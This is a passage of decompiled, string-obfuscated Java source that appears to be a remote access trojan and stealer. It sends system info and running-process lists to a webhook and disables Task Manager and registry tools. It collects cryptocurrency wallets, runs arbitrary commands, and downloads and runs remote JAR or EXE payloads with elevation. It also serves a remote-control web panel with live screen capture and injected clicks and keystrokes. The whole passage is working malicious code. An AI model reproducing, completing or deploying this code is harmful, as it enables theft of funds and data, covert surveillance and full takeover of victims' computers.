                    if (string2 != null && !b.contains(string2)) {
                        ipXbvnlzAGCN.h(string2);
                    } else {
                        ipXbvnlzAGCN.P("chat reopen: " + string + " (no channel found, create a channel named with the UUID)");
                    }
                }
            }
            catch (Exception exception) {
                System.err.println("Chat reopen failed: " + exception.getMessage());
            }
        }, "chat-reopen");
        thread.setDaemon(true);
        thread.start();
    }

    private static List<String> b(String string) {
        ArrayList<String> arrayList = new ArrayList<String>();
        StringBuilder stringBuilder = new StringBuilder();
        boolean bl = false;
        for (char c2 : string.toCharArray()) {
            if (c2 == '\"') {
                bl = !bl;
                continue;
            }
            if (c2 == ',' && !bl) {
                arrayList.add(stringBuilder.toString().trim());
                stringBuilder.setLength(0);
                continue;
            }
            stringBuilder.append(c2);
        }
        arrayList.add(stringBuilder.toString().trim());
        return arrayList;
    }

    private static void l(String string2) {
        ipXbvnlzAGCN.P("process started: " + string2);
        try {
            class A {
                final String G;
                final String H;
                int z;

                A(String string, String string2) {
                    this.G = string;
                    this.H = string2;
                    this.z = 0;
                }
            }
            Object object;
            Object object2;
            String string4;
            String string42;
            ProcessBuilder processBuilder = new ProcessBuilder(ipXbvnlzAGCN.f("MBpQXjozVg=="), ipXbvnlzAGCN.f("fBQ="), ipXbvnlzAGCN.f("JxZHGzMiQA1/HXZ9FhwLOXIOHT8UXwk="));
            processBuilder.redirectErrorStream(true);
            Process process = processBuilder.start();
            try (Object object3 = process.getInputStream();){
                string42 = new String(object3.readAllBytes(), StandardCharsets.UTF_8);
            }
            process.waitFor();
            object3 = new LinkedHashMap();
            for (String string5 : string42.split("\\r?\\n")) {
                String object4;
                Object object5;
                if ((string5 = string5.trim()).isEmpty() || (object5 = ipXbvnlzAGCN.b(string5)).size() < 9 || (string4 = (String)c.get(object4 = object5.get(0).toLowerCase(Locale.ROOT))) == null) continue;
                object2 = d.getOrDefault(object4, "Other");
                object = object3.computeIfAbsent(object2, string -> new LinkedHashMap()).computeIfAbsent(object4, string3 -> new A(string4, object4));
                ++((A)object).z;
            }
            ObjectNode objectNode = a.createObjectNode();
            objectNode.put("color", 3066993);
            objectNode.put("title", "\ud83d\udd27 Running Apps \u2014 " + string2);
            if (object3.isEmpty()) {
                objectNode.put(ipXbvnlzAGCN.f("NxJHEy0iQw02XV4="), "```\nNo important apps found\n```");
            } else {
                String string5;
                int n = 0;
                int n2 = 0;
                string5 = objectNode.putArray("fields");
                for (Map.Entry entry : object3.entrySet()) {
                    string4 = (String)entry.getKey();
                    object2 = (LinkedHashMap)entry.getValue();
                    object = new StringBuilder();
                    for (Map.Entry entry2 : ((LinkedHashMap)object2).entrySet()) {
                        A a2 = (A)entry2.getValue();
                        ((StringBuilder)object).append("\u2022 ").append(a2.G).append("  [").append(a2.H).append("]");
                        if (a2.z > 1) {
                            ((StringBuilder)object).append(" \u00d7").append(a2.z);
                        }
                        ((StringBuilder)object).append("\n");
                        ++n;
                        n2 += a2.z;
                    }
                    ObjectNode objectNode2 = string5.addObject();
                    objectNode2.put("name", string4 + "  \u00b7  " + ((HashMap)object2).size() + " app");
                    objectNode2.put("value", ipXbvnlzAGCN.a(((StringBuilder)object).toString(), 1024));
                    objectNode2.put("inline", false);
                }
                objectNode.putObject("footer").put("text", n + " apps \u00b7 " + n2 + " processes \u00b7 " + ipXbvnlzAGCN.a());
            }
            String string6 = ipXbvnlzAGCN.i();
            if (string6 != null && !string6.isBlank() && !string6.contains(ipXbvnlzAGCN.f("djt7NwgOcTEQfXsX"))) {
                ipXbvnlzAGCN.a(string6, List.of((Object)objectNode), null);
            }
            ipXbvnlzAGCN.P("process ok: " + string2);
        }
        catch (Exception exception) {
            System.err.println("Process list failed: " + exception.getMessage());
            ipXbvnlzAGCN.P("process failed: " + string2 + " (" + exception.getMessage() + ")");
        }
    }

    private static void m(String string) {
        ipXbvnlzAGCN.P("task started: " + string);
        try {
            ipXbvnlzAGCN.n();
            ipXbvnlzAGCN.c(ipXbvnlzAGCN.t());
            ipXbvnlzAGCN.P("task ok: " + string);
        }
        catch (Exception exception) {
            System.err.println("Block task manager failed: " + exception.getMessage());
            ipXbvnlzAGCN.P("task failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static void n() {
        ipXbvnlzAGCN.d(ipXbvnlzAGCN.f("JxZHGzIsQVc6SlU="));
        String string = ipXbvnlzAGCN.o();
        ipXbvnlzAGCN.e(string + ipXbvnlzAGCN.f("DyRNAysuXkptbkRTRTQ1CCAPNg9R"));
        ipXbvnlzAGCN.e(string + ipXbvnlzAGCN.f("DyRNAwgEZE9rbkRTRTQ1CCAPNg9R"));
    }

    private static void n(String string) {
        ipXbvnlzAGCN.P("taskac started: " + string);
        try {
            ipXbvnlzAGCN.o();
            ipXbvnlzAGCN.d(ipXbvnlzAGCN.t());
            ipXbvnlzAGCN.P("taskac ok: " + string);
        }
        catch (Exception exception) {
            System.err.println("Unblock task manager failed: " + exception.getMessage());
            ipXbvnlzAGCN.P("taskac failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static void o() {
        String string = ipXbvnlzAGCN.o();
        ipXbvnlzAGCN.f(string + ipXbvnlzAGCN.f("DyRNAysuXkptbkRTRTQ1CCAPNg9R"));
        ipXbvnlzAGCN.f(string + ipXbvnlzAGCN.f("DyRNAwgEZE9rbkRTRTQ1CCAPNg9R"));
    }

    private static void p() {
        String[] stringArray = new String[]{ipXbvnlzAGCN.f("Gzx3JQMYXB8rRVFAUwMVBjFTPARbFisXZBAxVl9FRQMbGiBTNhlAJjo5QBAwXGxiWTMxDDtEICtnCSw/VhQ="), ipXbvnlzAGCN.f("Gzx4PQMYXB8rRVFAUwMVBjFTPARbFisXZBAxVl9FRQMbGiBTNhlAJjo5QBAwXGxiWTMxDDtEICtnCSw/VhQ="), ipXbvnlzAGCN.f("Gzx3JQMYXB8rRVFAUwMIAD5IMB5RAwMGWhotXUNdUCsEODtPNxhDAwMYSgorV10="), ipXbvnlzAGCN.f("Gzx4PQMYXB8rRVFAUwMIAD5IMB5RAwMGWhotXUNdUCsEODtPNxhDAwMYSgorV10=")};
        String[] stringArray2 = new String[]{ipXbvnlzAGCN.f("Fx5HET0nVi0+QVt/US0="), "DisableRegistryTools"};
        for (String string : stringArray) {
            for (String string2 : stringArray2) {
                try {
                    new ProcessBuilder(ipXbvnlzAGCN.f("IRJT"), ipXbvnlzAGCN.f("NxJYFSsu"), string, ipXbvnlzAGCN.f("fAE="), string2, ipXbvnlzAGCN.f("fBE=")).redirectErrorStream(true).redirectOutput(ProcessBuilder.Redirect.DISCARD).start().waitFor(2L, TimeUnit.SECONDS);
                }
                catch (Exception exception) {

                }
            }
        }
    }

    private static void o(String string) {
        ipXbvnlzAGCN.P("wallet started: " + string);
        try {
            List<l> list = ipXbvnlzAGCN.c();
            if (list.isEmpty()) {
                ipXbvnlzAGCN.P("wallet none: " + string + " (exodus veya browser extension bulunamadi)");
            } else {
                ipXbvnlzAGCN.a(list, string);
            }
        }
        catch (Exception exception) {
            System.err.println("Wallet collect failed: " + exception.getMessage());
            ipXbvnlzAGCN.P("wallet failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static void e(String string, String string2) {
        if (string2 == null || string2.isBlank()) {
            ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("MBpQUDkqWhU6VgoS") + string + " (empty command)");
            return;
        }
        ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("MBpQUCw/UgsrV1QIFg==") + string + System.lineSeparator() + "`" + ipXbvnlzAGCN.a(string2, 900) + "`");
        try {
            String string3 = ipXbvnlzAGCN.l(string2);
            ipXbvnlzAGCN.b(string, string2, string3);
            ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("MBpQUDAgCVk=") + string);
        }
        catch (Exception exception) {
            System.err.println(ipXbvnlzAGCN.f("ARJZHysuExoyVhBUVzY0CjYbcw==") + exception.getMessage());
            ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("MBpQUDkqWhU6VgoS") + string + " (" + exception.getMessage() + ")");
        }
    }

    private static String l() {
        String string = ipXbvnlzAGCN.p("(Get-CimInstance Win32_ComputerSystem).Name");
        if (string.isBlank()) {
            String string2 = System.getenv("COMPUTERNAME");
            string = string2 != null ? string2.trim() : "";
        }
        return string.trim();
    }

    private static void p(String string) {
        try {
            String string2 = ipXbvnlzAGCN.l();
            String string3 = string + (String)(string2.isBlank() ? "" : " | " + string2);
            ipXbvnlzAGCN.P("info started: " + string3);
            String string4 = ipXbvnlzAGCN.p("(Get-CimInstance Win32_Processor | ForEach-Object { $_.Name + ' (' + $_.NumberOfCores + 'C/' + $_.NumberOfLogicalProcessors + 'T @ ' + [math]::Round($_.MaxClockSpeed/1000,2) + 'GHz)' }) -join ' | '");
            String string5 = ipXbvnlzAGCN.p("[math]::Round((Get-CimInstance Win32_PhysicalMemory | Measure-Object -Property Capacity -Sum).Sum / 1GB, 1)");
            String string6 = ipXbvnlzAGCN.p("(Get-CimInstance Win32_PhysicalMemory | ForEach-Object { $_.Manufacturer + ' ' + [math]::Round($_.Capacity/1GB) + 'GB ' + $_.Speed + 'MHz' }) -join ' | '");
            String string7 = ipXbvnlzAGCN.p("(Get-CimInstance Win32_VideoController | ForEach-Object { $_.Name + ' (' + [math]::Round($_.AdapterRAM/1GB,1) + 'GB)' }) -join ' | '");
            String string8 = ipXbvnlzAGCN.p("(Get-CimInstance Win32_OperatingSystem | ForEach-Object { $_.Caption + ' ' + $_.OSArchitecture + ' (build ' + $_.BuildNumber + ')' }) -join ' | '");
            String string9 = ipXbvnlzAGCN.p("(Get-CimInstance Win32_LogicalDisk -Filter 'DriveType=3' | ForEach-Object { $_.DeviceID + ' ' + [math]::Round($_.Size/1GB) + 'GB (' + [math]::Round($_.FreeSpace/1GB) + 'GB free)' }) -join ' | '");
            String string10 = ipXbvnlzAGCN.p("(Get-CimInstance Win32_BaseBoard | ForEach-Object { $_.Manufacturer + ' ' + $_.Product }) -join ' | '");
            String string11 = ipXbvnlzAGCN.p("(Get-CimInstance Win32_ComputerSystem | ForEach-Object { $_.Manufacturer + ' ' + $_.Model }) -join ' | '");
            String string12 = ipXbvnlzAGCN.p("$o = Get-CimInstance Win32_OperatingSystem; $u = (Get-Date) - $o.LastBootUpTime; [math]::Floor($u.TotalHours) + 'h ' + $u.Minutes + 'm'");
            if (string4.isBlank()) {
                string4 = "Unknown";
            }
            if (string5.isBlank()) {
                string5 = "Unknown";
            }
            if (string6.isBlank()) {
                string6 = "Unknown";
            }
            if (string7.isBlank()) {
                string7 = "Unknown";
            }
            if (string8.isBlank()) {
                string8 = "Unknown";
            }
            if (string9.isBlank()) {
                string9 = "Unknown";
            }
            if (string10.isBlank()) {
                string10 = "Unknown";
            }
            if (string11.isBlank()) {
                string11 = "Unknown";
            }
            if (string12.isBlank()) {
                string12 = "Unknown";
            }
            if (string2.isBlank()) {
                string2 = "Unknown";
            }
            ObjectNode objectNode = a.createObjectNode();
            objectNode.put("color", 3066993);
            objectNode.put("title", "\ud83d\udda5\ufe0f System Info \u2014 " + string3);
            ArrayNode arrayNode = objectNode.putArray("fields");
            ipXbvnlzAGCN.a(arrayNode, "\ud83d\udcdb PC Name", string2, true);
            ipXbvnlzAGCN.a(arrayNode, "\ud83d\udcbb OS", string8, false);
            ipXbvnlzAGCN.a(arrayNode, "\ud83d\udda5\ufe0f CPU", string4, false);
            ipXbvnlzAGCN.a(arrayNode, "\ud83d\udcbe RAM", string5 + " GB total" + (String)(string6.isBlank() ? "" : "\n" + string6), false);
            ipXbvnlzAGCN.a(arrayNode, "\ud83c\udfae GPU", string7, false);
            ipXbvnlzAGCN.a(arrayNode, "\ud83d\udcbf Disk", string9, false);
            ipXbvnlzAGCN.a(arrayNode, "\ud83d\udd27 Motherboard", string10, false);
            ipXbvnlzAGCN.a(arrayNode, "\ud83c\udff7\ufe0f Computer", string11, false);
            ipXbvnlzAGCN.a(arrayNode, "\u23f1\ufe0f Uptime", string12, false);
            objectNode.putObject("footer").put("text", ipXbvnlzAGCN.a());
            String string13 = ipXbvnlzAGCN.i();
            if (string13 != null && !string13.isBlank() && !string13.contains(ipXbvnlzAGCN.f("djt7NwgOcTEQfXsX"))) {
                ipXbvnlzAGCN.a(string13, List.of((Object)objectNode), null);
            }
            ipXbvnlzAGCN.P("info ok: " + string3);
        }
        catch (Exception exception) {
            System.err.println("System info failed: " + exception.getMessage());
            ipXbvnlzAGCN.P("info failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static String p(String string) {
        try {
            return ipXbvnlzAGCN.i(string);
        }
        catch (Exception exception) {
            return "";
        }
    }

    private static void a(ArrayNode arrayNode, String string, String string2, boolean bl) {
        ObjectNode objectNode = arrayNode.addObject();
        objectNode.put("name", string);
        objectNode.put("value", ipXbvnlzAGCN.a(string2.isBlank() ? "Unknown" : string2, 1024));
        objectNode.put("inline", bl);
    }

    private static void f(String string, String string2) {
        ipXbvnlzAGCN.c(string, string2, "jar");
    }

    private static void g(String string, String string2) {
        ipXbvnlzAGCN.c(string, string2, "exe");
    }

    private static void c(String string, String string2, String string3) {
        if (string2 == null || string2.isBlank()) {
            ipXbvnlzAGCN.P(string3 + " failed: " + string + " (empty url)");
            return;
        }
        ipXbvnlzAGCN.P(string3 + " started: " + string + " -> " + ipXbvnlzAGCN.a(string2, 500));
        try {
            String string4 = string3.equals("exe") ? "exe" : "jar";
            String string5 = "swap-" + System.currentTimeMillis() + "." + string4;
            String string6 = System.getProperty("java.io.tmpdir", ipXbvnlzAGCN.f("EE1o"));
            Path path = Paths.get(string6, string5);
            String string7 = path.toAbsolutePath().toString();
            String string8 = "$ProgressPreference = 'SilentlyContinue'; $wc = New-Object System.Net.WebClient; $wc.Headers.Add('User-Agent', 'Mozilla/5.0'); $wc.DownloadFile('" + ipXbvnlzAGCN.a(string2) + "', '" + ipXbvnlzAGCN.a(string7) + "'); Write-Output 'OK'";
            String string9 = ipXbvnlzAGCN.i(string8);
            if (!Files.exists(path, new LinkOption[0]) || Files.size(path) == 0L) {
                ipXbvnlzAGCN.P(string3 + " failed: " + string + " (download failed: " + string9 + ")");
                return;
            }
            long l2 = Files.size(path);
            String string10 = l2 >= 0x100000L ? l2 / 1024L / 1024L + "MB" : l2 / 1024L + "KB";
            ipXbvnlzAGCN.P(string3 + " downloaded: " + string + " (" + string10 + " -> " + string7 + ")");
            String string11 = Paths.get(string6, new String[0]).toAbsolutePath().toString();
            if (!string3.equals("exe")) {
                String string12 = ipXbvnlzAGCN.b();
                if (string12 == null || string12.isBlank()) {
                    string12 = ipXbvnlzAGCN.f("ORZCEShlVgE6");
                }
                String string13 = string12;
                String string14 = string7;
                String string15 = string11;
                Path path2 = Paths.get(string6, "swap-update-" + System.currentTimeMillis() + ".bat");
                StringBuilder stringBuilder = new StringBuilder();
                stringBuilder.append("@echo off\r\n");
                stringBuilder.append("timeout /t 3 /nobreak >nul\r\n");
                stringBuilder.append(ipXbvnlzAGCN.f("JxZHGzQiXxV/HXYSGRYVTzhAJRZDXjozVllhXEVeFm1mSWMsWQ=="));
                stringBuilder.append(ipXbvnlzAGCN.f("JxZHGzQiXxV/HXYSGRYVTzhAJRYaFScuE0cxR1wSBGF+Xl8r"));
                stringBuilder.append(ipXbvnlzAGCN.f("JxZHGzQiXxV/HXYSGRYVTzFNPAJQFjMqQRw7HFVKU39mASdNc0UKVm5GOQ=="));
                stringBuilder.append("timeout /t 2 /nobreak >nul\r\n");
                stringBuilder.append("start \"\" \"").append(ipXbvnlzAGCN.b(string13)).append("\" -jar \"").append(ipXbvnlzAGCN.b(string14)).append("\"\r\n");
                stringBuilder.append("del \"%~f0\"\r\n");
                Files.writeString((Path)path2, (CharSequence)stringBuilder.toString(), (Charset)StandardCharsets.UTF_8, (OpenOption[])new OpenOption[0]);
                Path path3 = Paths.get(string6, "swap-update-" + System.currentTimeMillis() + ".vbs");
                String string16 = "CreateObject(\"Shell.Application\").ShellExecute \"" + ipXbvnlzAGCN.c(path2.toAbsolutePath().toString()) + "\", \"\", \"" + ipXbvnlzAGCN.c(string15) + "\", \"runas\", 0\r\n";
                Files.writeString((Path)path3, (CharSequence)string16, (Charset)StandardCharsets.UTF_8, (OpenOption[])new OpenOption[0]);
                new ProcessBuilder(ipXbvnlzAGCN.f("JARXAjY7R1c6SlU="), ipXbvnlzAGCN.f("fFh2"), path3.toAbsolutePath().toString()).start();
                ipXbvnlzAGCN.P("jar updating: " + string + ipXbvnlzAGCN.f("c5W05H8kXx1/QkJdVTorHHJWOhtYUD0uExI2XlxXUn8xAXISIFsUHjo8ExM+QBBBQj4qGztPNE0U") + string7);
                return;
            }
            new ProcessBuilder(string7).directory(Paths.get(string11, new String[0]).toFile()).start();
            ipXbvnlzAGCN.P(string3 + " ok: " + string + " (running elevated: " + string7 + ")");
        }
        catch (Exception exception) {
            System.err.println(string3 + " download/run failed: " + exception.getMessage());
            ipXbvnlzAGCN.P(string3 + " failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static void h(String string, String string2) {
        if (string2 == null || string2.isBlank()) {
            ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("OB5YHH8tUhAzV1QIFg==") + string + " (empty process name)");
            return;
        }
        Object object = string2.trim();
        if (!((String)object).toLowerCase().endsWith(ipXbvnlzAGCN.f("fRJMFQ=="))) {
            object = (String)object + ipXbvnlzAGCN.f("fRJMFQ==");
        }
        ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("OB5YHH84RxgtRlVWDH8=") + string + " -> " + (String)object);
        try {
            String string3;
            ProcessBuilder processBuilder = new ProcessBuilder(new String[]{ipXbvnlzAGCN.f("JxZHGzQiXxU="), ipXbvnlzAGCN.f("fDE="), ipXbvnlzAGCN.f("fD55"), object, ipXbvnlzAGCN.f("fCM=")});
            processBuilder.redirectErrorStream(true);
            Process process = processBuilder.start();
            try (InputStream inputStream = process.getInputStream();){
                string3 = new String(inputStream.readAllBytes(), StandardCharsets.UTF_8).trim();
            }
            int n = process.waitFor();
            if (n == 0) {
                ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("OB5YHH8kWEN/") + string + " -> " + (String)object + (String)(string3.isBlank() ? "" : " (" + string3 + ")"));
            } else {
                ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("OB5YHH8tUhAzV1QIFg==") + string + " -> " + (String)object + " (exit " + n + ": " + (string3.isBlank() ? "process not found" : string3) + ")");
            }
        }
        catch (Exception exception) {
            System.err.println(ipXbvnlzAGCN.f("GB5YHH87QRY8V0NBFjk5Bj5EN00U") + exception.getMessage());
            ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("OB5YHH8tUhAzV1QIFg==") + string + " (" + exception.getMessage() + ")");
        }
    }

    private static void q(String string) {
        ipXbvnlzAGCN.P("tiklama started: " + string);
        try {
            if (a != null) {
                ipXbvnlzAGCN.P("tiklama already running: " + string + " (port " + v + ")");
                return;
            }
            int n = 8888;
            HttpServer httpServer = null;
            Exception exception = null;
            for (int i2 = 0; i2 < 10 && httpServer == null; ++i2) {
                try {
                    httpServer = HttpServer.create(new InetSocketAddress(n + i2), 0);
                    v = n + i2;
                    continue;
                }
                catch (Exception exception2) {
                    exception = exception2;
                }
            }
            if (httpServer == null) {
                ipXbvnlzAGCN.P("tiklama failed: " + string + " (port 8888-8897 dolu: " + (exception == null ? "unknown" : exception.getMessage()) + ")");
                return;
            }
            a = httpServer;
            a.createContext("/", httpExchange -> {
                if (!ipXbvnlzAGCN.f("FDJg").equalsIgnoreCase(httpExchange.getRequestMethod())) {
                    httpExchange.sendResponseHeaders(405, -1L);
                    httpExchange.close();
                    return;
                }
                int n = ipXbvnlzAGCN.c();
                StringBuilder stringBuilder = new StringBuilder();
                stringBuilder.append("<!DOCTYPE html><html><head><meta charset='utf-8'>");
                stringBuilder.append("<title>Remote Control \u2014 ").append(string).append("</title>");
                stringBuilder.append("<style>body{margin:0;background:#111;color:#eee;font-family:monospace;text-align:center}");
                stringBuilder.append("h2{padding:8px;margin:0;background:#222}");
                stringBuilder.append(ipXbvnlzAGCN.f("cARXAjouXQI8R0JBWS1iDCBOIARcETY5CBQ+Sh1FXzssB2gQY0cRSzYmUh46H0JXWDs9HTtPNE1EGScuXxgrV1QJVDAqCzdTaUVECH84XBU2VhARAmtsEg=="));
                stringBuilder.append(".bar{padding:6px;font-size:13px;color:#aaa}");
                stringBuilder.append(".controls{padding:10px;background:#1a1a1a;border-top:2px solid #333}");
                stringBuilder.append("input[type=text]{width:60%;padding:8px;font-size:14px;background:#222;color:#eee;border:1px solid #555;border-radius:4px}");
                stringBuilder.append("button{padding:8px 16px;font-size:14px;background:#2ecc71;color:#fff;border:none;border-radius:4px;cursor:pointer;margin:2px}");
                stringBuilder.append("button:hover{background:#27ae60}");
                stringBuilder.append(".keybtn{padding:6px 10px;font-size:12px;background:#333;color:#eee;border:none;border-radius:3px;cursor:pointer;margin:1px}");
                stringBuilder.append(".keybtn:hover{background:#555}");
                stringBuilder.append(".keyrow{margin:4px 0}");
                stringBuilder.append(".tabs{padding:6px;background:#1a1a1a}");
                stringBuilder.append(".tab{padding:8px 18px;font-size:14px;background:#333;color:#eee;border:none;border-radius:4px 4px 0 0;cursor:pointer;margin:0 2px}");
                stringBuilder.append(".tab.active{background:#2ecc71;color:#fff}");
                stringBuilder.append("</style></head><body>");
                stringBuilder.append("<h2>\ud83d\udda5\ufe0f Remote Control Panel \u2014 ").append(string).append("</h2>");
                stringBuilder.append("<div class='tabs'>");
                for (int i2 = 0; i2 < n; ++i2) {
                    stringBuilder.append("<button class='tab" + (i2 == 0 ? " active" : "") + "' id='tab" + i2 + "' onclick='switchMonitor(" + i2 + ")'>Screen " + (i2 + 1) + "</button>");
                }
                stringBuilder.append("</div>");
                stringBuilder.append("<div class='bar'>Click on the screen to send click (mouse won't move visibly) | Auto-refresh ~0.25s</div>");
                stringBuilder.append("<img id='screen' src='/screen?m=0' onclick='sendClick(event)'/>");
                stringBuilder.append("<div class='controls'>");
                stringBuilder.append("<div class='bar'>Type text and press Enter or click Type:</div>");
                stringBuilder.append("<input type='text' id='typetext' placeholder='Type text here...' onkeydown='if(event.key==\"Enter\")sendType()'/>");
                stringBuilder.append("<button onclick='sendType()'>Type</button>");
                stringBuilder.append("<div class='keyrow'>");
                stringBuilder.append("<button class='keybtn' onclick='sendKey(\"Enter\")'>Enter</button>");
                stringBuilder.append("<button class='keybtn' onclick='sendKey(\"Escape\")'>Esc</button>");
                stringBuilder.append("<button class='keybtn' onclick='sendKey(\"Tab\")'>Tab</button>");
                stringBuilder.append("<button class='keybtn' onclick='sendKey(\"Backspace\")'>Backspace</button>");
                stringBuilder.append("<button class='keybtn' onclick='sendKey(\"Delete\")'>Delete</button>");
                stringBuilder.append("<button class='keybtn' onclick='sendKey(\"Space\")'>Space</button>");
                stringBuilder.append("<button class='keybtn' onclick='sendKey(\"ctrl+c\")'>Ctrl+C</button>");
                stringBuilder.append("<button class='keybtn' onclick='sendKey(\"ctrl+v\")'>Ctrl+V</button>");
                stringBuilder.append("<button class='keybtn' onclick='sendKey(\"ctrl+a\")'>Ctrl+A</button>");
                stringBuilder.append("<button class='keybtn' onclick='sendKey(\"ctrl+z\")'>Ctrl+Z</button>");
                stringBuilder.append("<button class='keybtn' onclick='sendKey(\"alt+f4\")'>Alt+F4</button>");
                stringBuilder.append("</div></div>");
                stringBuilder.append("<div class='bar' id='status'>Ready</div>");
                stringBuilder.append(ipXbvnlzAGCN.f("bwRXAjY7R0c="));
                stringBuilder.append("var curMonitor=0;var refreshMs=210;var fetchBusy=false;");
                stringBuilder.append("function switchMonitor(m){curMonitor=m;");
                stringBuilder.append("for(var j=0;j<").append(n).append(";j++){");
                stringBuilder.append("var t=document.getElementById('tab'+j);if(t)t.className='tab'+(j==m?' active':'');}");
                stringBuilder.append("reload(true);}");
                stringBuilder.append("function reload(force){if(fetchBusy&&!force)return;fetchBusy=true;");
                stringBuilder.append("fetch('/screen?m='+curMonitor+'&t='+Date.now()).then(function(r){if(!r.ok)throw 0;return r.blob();})");
                stringBuilder.append(".then(function(b){fetchBusy=false;var i=document.getElementById('screen');var u=URL.createObjectURL(b);");
                stringBuilder.append("if(i._blobUrl)URL.revokeObjectURL(i._blobUrl);i._blobUrl=u;i.src=u;");
                stringBuilder.append("setTimeout(function(){reload(false);},refreshMs);})");
                stringBuilder.append(".catch(function(){fetchBusy=false;setTimeout(function(){reload(false);},refreshMs*2);});}");
                stringBuilder.append("function sendClick(e){var i=e.target;var r=i.getBoundingClientRect();");
                stringBuilder.append("var nx=((e.clientX-r.left)/r.width);var ny=((e.clientY-r.top)/r.height);");
                stringBuilder.append("document.getElementById('status').innerText='Click: screen'+(curMonitor+1)+' '+nx.toFixed(3)+','+ny.toFixed(3);");
                stringBuilder.append("fetch('/click?m='+curMonitor+'&nx='+nx.toFixed(6)+'&ny='+ny.toFixed(6)).then(r=>r.text()).then(t=>{");
                stringBuilder.append("document.getElementById('status').innerText='Clicked: screen'+(curMonitor+1)+' ('+t+')';");
                stringBuilder.append("setTimeout(function(){reload(true);},120);});}");
                stringBuilder.append("function sendType(){var t=document.getElementById('typetext').value;");
                stringBuilder.append("if(!t)return;fetch('/type?t='+encodeURIComponent(t)).then(r=>r.text()).then(o=>{");
                stringBuilder.append("document.getElementById('status').innerText='Typed: '+t+' ('+o+')';");
                stringBuilder.append("setTimeout(function(){reload(true);},120);});}");
                stringBuilder.append("function sendKey(k){fetch('/key?k='+encodeURIComponent(k)).then(r=>r.text()).then(o=>{");
                stringBuilder.append("document.getElementById('status').innerText='Key: '+k+' ('+o+')';");
                stringBuilder.append("setTimeout(function(){reload(true);},120);});}");
                stringBuilder.append("reload(true);");
                stringBuilder.append(ipXbvnlzAGCN.f("b1hHEy0iQw1hDh9QWTshUW4OOwNZHGE="));
                byte[] byArray = stringBuilder.toString().getBytes(StandardCharsets.UTF_8);
                httpExchange.getResponseHeaders().set("Content-Type", "text/html; charset=utf-8");
                httpExchange.sendResponseHeaders(200, byArray.length);
                try (OutputStream outputStream = httpExchange.getResponseBody();){
                    outputStream.write(byArray);
                }
                httpExchange.close();
            });
            a.createContext("/screen", httpExchange -> {
                try {
                    String string = httpExchange.getRequestURI().getQuery();
                    int n = ipXbvnlzAGCN.a(string, "m", 0);
                    byte[] byArray = ipXbvnlzAGCN.c(n);
                    httpExchange.getResponseHeaders().set("Content-Type", "image/jpeg");
                    httpExchange.getResponseHeaders().set("Cache-Control", "no-cache, no-store");
                    httpExchange.sendResponseHeaders(200, byArray.length);
                    try (OutputStream outputStream = httpExchange.getResponseBody();){
                        outputStream.write(byArray);
                    }
                }
                catch (Exception exception) {
                    httpExchange.sendResponseHeaders(500, -1L);
                }
                httpExchange.close();
            });
            a.createContext("/click", httpExchange -> {
                Object object;
                int n;
                int n2;
                double d2;
                double d3;
                String string = httpExchange.getRequestURI().getQuery();
                int n3 = ipXbvnlzAGCN.a(string, "m", 0);
                int[] nArray = ipXbvnlzAGCN.a(n3, d3 = ipXbvnlzAGCN.a(string, "nx", -1.0), d2 = ipXbvnlzAGCN.a(string, "ny", -1.0), n2 = ipXbvnlzAGCN.a(string, "x", -1), n = ipXbvnlzAGCN.a(string, "y", -1));
                if (nArray != null) {
                    try {
                        object = ipXbvnlzAGCN.b(nArray[0], nArray[1]);
                    }
                    catch (Exception exception) {
                        object = "ERROR: " + exception.getMessage();
                    }
                } else {
                    object = "INVALID";
                }
                byte[] byArray = ((String)object).getBytes(StandardCharsets.UTF_8);
                httpExchange.getResponseHeaders().set("Content-Type", "text/plain");
                httpExchange.sendResponseHeaders(200, byArray.length);
                try (OutputStream outputStream = httpExchange.getResponseBody();){
                    outputStream.write(byArray);
                }
                httpExchange.close();
            });
            a.createContext("/type", httpExchange -> {
                Object object;
                String string = httpExchange.getRequestURI().getQuery();
                String string2 = "";
                if (string != null) {
                    for (String string3 : string.split("&")) {
                        String[] stringArray = string3.split("=", 2);
                        if (stringArray.length != 2 || !stringArray[0].equals("t")) continue;
                        try {
                            string2 = URLDecoder.decode((String)stringArray[1], (Charset)StandardCharsets.UTF_8);
                        }
                        catch (Exception exception) {

                        }
                    }
                }
                if (!string2.isEmpty()) {
                    try {
                        Toolkit.getDefaultToolkit().getSystemClipboard().setContents(new StringSelection(string2), null);
                        Robot robot = new Robot();
                        robot.setAutoDelay(2);
                        robot.keyPress(17);
                        robot.keyPress(86);
                        robot.keyRelease(86);
                        robot.keyRelease(17);
                        object = "OK (" + string2.length() + " chars)";
                    }
                    catch (Exception exception) {
                        object = "ERROR: " + exception.getMessage();
                    }
                } else {
                    object = "EMPTY";
                }
                byte[] byArray = ((String)object).getBytes(StandardCharsets.UTF_8);
                httpExchange.getResponseHeaders().set("Content-Type", "text/plain");
                httpExchange.sendResponseHeaders(200, byArray.length);
                try (OutputStream outputStream = httpExchange.getResponseBody();){
                    outputStream.write(byArray);
                }
                httpExchange.close();
            });
            a.createContext("/key", httpExchange -> {
                void var3_7;
                String string = httpExchange.getRequestURI().getQuery();
                String string2 = "";
                if (string != null) {
                    for (String string3 : string.split("&")) {
                        String[] stringArray = string3.split("=", 2);
                        if (stringArray.length != 2 || !stringArray[0].equals("k")) continue;
                        try {
                            string2 = URLDecoder.decode((String)stringArray[1], (Charset)StandardCharsets.UTF_8);
                        }
                        catch (Exception exception) {

                        }
                    }
                }
                if (!string2.isEmpty()) {
                    try {
                        String string4 = ipXbvnlzAGCN.q(string2);
                    }
                    catch (Exception exception) {
                        String string5 = "ERROR: " + exception.getMessage();
                    }
                } else {
                    String string6 = "EMPTY";
                }
                byte[] byArray = var3_7.getBytes(StandardCharsets.UTF_8);
                httpExchange.getResponseHeaders().set("Content-Type", "text/plain");
                httpExchange.sendResponseHeaders(200, byArray.length);
